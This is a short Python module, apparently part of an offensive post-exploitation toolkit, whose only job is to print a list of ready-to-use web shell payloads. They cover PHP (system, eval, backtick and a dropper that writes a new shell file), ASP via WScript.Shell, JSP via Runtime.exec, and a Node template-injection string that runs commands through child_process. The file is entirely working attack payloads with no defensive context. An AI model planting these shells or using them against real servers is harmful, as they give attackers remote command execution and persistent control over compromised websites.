#!/usr/bin/env python3
# modules/post/webshell.py - Simple webshells

from utils.color import green, cyan, yellow

def run():
    print(cyan("\n[+] Webshells"))

    print(yellow("\n[*] PHP mini"))
    print(green("  <?php system($_GET['c']); ?>"))
    print(green("  <?php eval($_POST['x']); ?>"))
    print(green("  <?php `$_GET[0]`; ?>"))

    print(yellow("\n[*] PHP one-liner upload"))
    print(green("  <?php file_put_contents('s.php','<?php system($_GET[\"c\"]);?>'); ?>"))

    print(yellow("\n[*] ASP"))
    print(green("  <% Response.Write(CreateObject(\"WScript.Shell\").Exec(Request.QueryString(\"c\")).StdOut.ReadAll()) %>"))

    print(yellow("\n[*] JSP"))
    print(green("""  <% Runtime.getRuntime().exec(request.getParameter("c")); %>"""))

    print(yellow("\n[*] Node (if template injection)"))
    print(green("  {{constructor.constructor('return process')().mainModule.require('child_process').execSync('id')}}"))

if __name__ == "__main__":
    run()
